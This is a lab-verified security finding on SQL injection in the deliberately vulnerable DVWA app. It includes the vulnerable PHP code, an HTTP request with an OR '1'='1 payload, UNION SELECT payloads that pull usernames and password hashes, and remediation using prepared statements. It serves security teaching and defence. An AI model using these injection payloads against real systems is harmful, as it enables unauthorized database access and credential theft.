# APPSEC-001 — SQL Injection in DVWA User Lookup

| Field | Value |
| --- | --- |
| **Severity** | High |
| **CVSS 3.1** | `8.8` — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **CWE** | CWE-89: Improper Neutralization of Special Elements used in an SQL Command |
| **OWASP 2021** | A03:2021 Injection |
| **Target** | `http://localhost:8080/vulnerabilities/sqli/` (DVWA, Security Level: Low) |
| **Auth** | Low-privileged application user (`admin` / `password`) |
| **Status** | Lab verified |

## Summary

The `id` parameter of the DVWA SQL Injection page is concatenated directly into a SQL query without parameterization. An authenticated user can break out of the string literal to bypass row restrictions and read arbitrary data from the application's database, including password hashes.

## Root Cause (Low level)

The vulnerable PHP query pattern directly interpolates user input:

```php
$id = $_GET['id'];
$query = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
$result = mysqli_query($mysqli, $query);
```

Because `$id` is placed inside single quotes with no escaping or parameter binding, attacker-supplied quote characters alter the SQL grammar.

## Reproduction

1. Start DVWA locally: `docker run --rm -d --name dvwa -p 8080:80 vulnerables/web-dvwa`, log in with `admin` / `password`, and click **Create / Reset Database** on `/setup.php`.
2. Set **DVWA Security** to `Low`, open **SQL Injection**, and submit `id=1`.
3. Intercept the request in Burp Suite (or use the browser URL) and change `id`:

```http
GET /vulnerabilities/sqli/?id=1'+OR+'1'='1'--+-&Submit=Submit HTTP/1.1
Host: localhost:8080
Cookie: PHPSESSID=<your-lab-session>; security=low
```

4. Observe that all user rows are returned instead of only `user_id = 1`.

### Confirming UNION-based data extraction

Determine the column count (the query selects two columns: `first_name`, `last_name`):

```text
1' UNION SELECT NULL, NULL -- -
1' UNION SELECT NULL, user -- -
1' UNION SELECT user, password FROM users -- -
```

The `users` table holds `user` and MD5-hashed `password` values in DVWA. In a real engagement, **do not dump user tables or credentials** — extract only a minimal, non-sensitive proof such as `database()` or `current_user()`, and agree on evidence handling in the rules of engagement.

```text
1' UNION SELECT database(), current_user() -- -
```

### Medium / High variants

Higher DVWA levels change input handling (POST transport, escaping, and row limits). Read the lab's own source files at `/vulnerabilities/sqli/source/{low,medium,high}.php` inside the container and verify each defense empirically instead of relying on memorized payloads. This is also why **escaping alone is not a substitute for parameterized queries**: quote handling, character sets, and query context (string vs numeric vs `LIKE` vs `ORDER BY`) vary across code paths.

## Proof of Impact

- **Confidentiality:** Read data belonging to other users and database metadata (`information_schema`).
- **Integrity:** Depending on DB account privileges, `UNION SELECT ... INTO OUTFILE` or stacked queries (not supported on all drivers) can lead to file write or data modification.
- **Availability:** Error-based or time-based injection can be leveraged for denial of service (out of scope for this lab and real engagements).

## Remediation

### Primary fix — parameterized queries (prepared statements)

```php
$id = filter_input(INPUT_GET, 'id', FILTER_VALIDATE_INT);
if ($id === false || $id === null) {
    http_response_code(400);
    exit('Invalid user ID');
}

$stmt = $mysqli->prepare('SELECT first_name, last_name FROM users WHERE user_id = ?');
$stmt->bind_param('i', $id);
$stmt->execute();
$result = $stmt->get_result();
```

Parameters are transmitted separately from the SQL statement, so user input can never change query structure.

### Defense in depth

- Apply **least privilege** to the application's DB account: no `FILE`, `SUPER`, `DROP`, or cross-schema access.
- Validate input types and bounds allowlisting (`FILTER_VALIDATE_INT`).
- Use an ORM safely (avoid raw string interpolation into `rawQuery` / `$whereRaw`).
- Add WAF rules and database activity monitoring as an extra layer, not the primary control.
- Add a regression test asserting that `' OR '1'='1` returns no unauthorized rows.

## References

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89](https://cwe.mitre.org/data/definitions/89.html)
- [PortSwigger Web Security Academy: SQL injection](https://portswigger.net/web-security/sql-injection)
